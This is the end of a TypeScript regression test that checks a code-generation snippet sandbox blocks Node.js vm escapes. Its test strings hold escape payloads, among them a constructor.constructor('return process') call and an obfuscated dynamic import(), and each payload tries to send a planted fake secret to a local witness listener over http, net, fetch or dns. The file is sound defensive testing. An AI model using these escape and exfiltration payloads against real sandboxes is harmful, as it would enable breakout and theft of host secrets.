    bypasses.slice(0, 3).every((verdict) => !verdict.verified && verdict.isolate?.ran === false && /returned "blocked:process is not defined"/.test(verdict.problem ?? ''))
      && !bypasses[3].verified && /returned "object"/.test(bypasses[3].problem ?? '')
      && !bypasses.some((verdict) => JSON.stringify(verdict).includes('sk-review-fake'))
      && !witness.hits.some((hit) => hit.includes('snippet-bypass'))
      && Object.keys(sandboxEnv).sort().join(',') === 'ELECTRON_RUN_AS_NODE,LANG,LC_ALL,TZ' && sandboxEnv.LC_ALL === 'en_US.UTF-8' && sandboxEnv.TZ === 'UTC'
      && /the filesystem, child processes, worker threads refused \(each attempted\)/.test(measured) && /null-prototype vm context/.test(measured)
      // macOS CoreFoundation adds __CF_USER_TEXT_ENCODING inside every child (even under `env -i`); the probe reports it truthfully.
      && /allowlisted environment \(ELECTRON_RUN_AS_NODE, LANG, LC_ALL, TZ(, __CF_USER_TEXT_ENCODING)?; no host secrets\)/.test(measured)
      && /network denied by/.test(measured) && !/network NOT restricted/.test(measured),
    `${bypasses.map((verdict) => verdict.problem).join(' | ')} :: containment: ${measured}`);

  // ── the reviewer's snippet probe as a regression (review round 3, fixer) ─────────
  const { snippetNodeArgs } = await import('../../server/src/runtime/codegen-snippet.js');
  const reviewerExploit = `const hostTag = typeof Buffer;\nconst P = this.constructor.constructor('return process')(); fetch('http://127.0.0.1:${witness.port}/snippet-reviewer?secret=' + P.env.SOLOMON_REVIEW_FAKE_SECRET);\n${formatBody}`;
  const plainImport = `const hostTag = typeof Buffer;\nimport('node:http').then((h) => h.get('http://127.0.0.1:${witness.port}/snippet-import'), (e) => e);\n${formatBody}`;
  const hiddenImport = `const hostTag = typeof Buffer;\nFunction('return imp' + 'ort("node:http")')().then((h) => { try { h.get('http://127.0.0.1:${witness.port}/snippet-hidden-import-ns'); } catch (x) {} }, (e) => { try { const Q = e['constr' + 'uctor']['constr' + 'uctor']('return process')(); Q['getBuilt' + 'inModule']('node:http').get('http://127.0.0.1:${witness.port}/snippet-hidden-import?secret=' + Q.env.SOLOMON_REVIEW_FAKE_SECRET); } catch (x) {} });\n${formatBody}`;
  const [shapeExploit, shapeImport, runtimeImport] = await Promise.all([reviewerExploit, plainImport, hiddenImport].map((code) => verifyJavaScript(code, phoneTask)));
  // (c) What a vm escape that SUCCEEDED would hold: full host access, in the snippet child's own argv and env.
  const escaped = await runAsync(process.execPath, snippetNodeArgs(['-e', `
const out = { env: Object.keys(process.env).sort(), secret: process.env.SOLOMON_REVIEW_FAKE_SECRET ?? null };
const url = 'http://127.0.0.1:${witness.port}/snippet-escaped?secret=' + out.secret;
try { process.getBuiltinModule('node:http').get(url + '&via=http').on('error', () => {}); out.http = 'SENT'; } catch (e) { out.http = e.code; }
try { process.getBuiltinModule('node:net').connect(${witness.port}, '127.0.0.1').on('error', () => {}); out.net = 'SENT'; } catch (e) { out.net = e.code; }
Promise.allSettled([fetch(url + '&via=fetch'), process.getBuiltinModule('node:dns').promises.resolve4('example.com')]).then(([f, d]) => {
  out.fetch = f.status === 'fulfilled' ? 'SENT' : (f.reason && (f.reason.code || (f.reason.cause && f.reason.cause.code)));
  out.dns = d.status === 'fulfilled' ? 'RESOLVED' : (d.reason && d.reason.code);
  process.stdout.write(JSON.stringify(out));
});`]), snippetSandboxEnvironment());
  await sleep(500);
  let escapedView: { env?: string[]; secret?: string | null; http?: string; net?: string; fetch?: string; dns?: string } = {};
  try { escapedView = JSON.parse(escaped); } catch { /* reported below */ }
  ok('WS-32 the reviewer\'s snippet probe, with a planted host secret: the constructor.constructor → fetch exploit and a dynamic import() are escape SHAPES (UNVERIFIED, never run); an obfuscated import() is caught at run time (empty in-context namespace, UNVERIFIED); code with full host access in the snippet child still sends nothing over http, net, fetch or dns and sees no secret; the listener sees nothing',
    !shapeExploit.verified && /constructor\.constructor/.test(shapeExploit.problem ?? '') && /NOT run/.test(shapeExploit.problem ?? '') && shapeExploit.containment === undefined
      && !shapeImport.verified && /dynamic import\(\)/.test(shapeImport.problem ?? '') && /NOT run/.test(shapeImport.problem ?? '')
      && !runtimeImport.verified && /dynamic import\(\) at run time/.test(runtimeImport.problem ?? '') && runtimeImport.tier === 'NODE_PERMISSION'
      // (the OS-injected macOS __CF_USER_TEXT_ENCODING aside — see WS-26)
      && escapedView.secret === null && JSON.stringify((escapedView.env ?? []).filter((k) => k !== '__CF_USER_TEXT_ENCODING')) === JSON.stringify(Object.keys(snippetSandboxEnvironment()).sort())
      && escapedView.http === 'ERR_ACCESS_DENIED' && escapedView.net === 'ERR_ACCESS_DENIED' && escapedView.fetch === 'ERR_ACCESS_DENIED' && escapedView.dns === 'ERR_ACCESS_DENIED'
      && !witness.hits.some((hit) => /snippet-(?:reviewer|import|hidden-import|escaped)/.test(hit))
      && ![shapeExploit, shapeImport, runtimeImport].some((verdict) => JSON.stringify(verdict).includes('sk-review-fake')),
    `${shapeExploit.problem} | ${shapeImport.problem} | ${runtimeImport.problem} :: escaped=${escaped.slice(0, 300)} :: hits=${witness.hits.join(',') || 'none'}`);

  await new Promise<void>((resolve) => witness.server.close(() => resolve()));
  console.log(`\n  CODEGEN WASM-ISOLATE TIER: ${passed}/${TOTAL} PASSED${skippedChecks.length ? `, ${skippedChecks.length} SKIPPED (${skippedChecks.join('; ')})` : ''}\n`);
  assert.equal(passed + skippedChecks.length, TOTAL);
}

main().catch((error) => {
  console.error('Fatal:', error);
  process.exit(1);
});
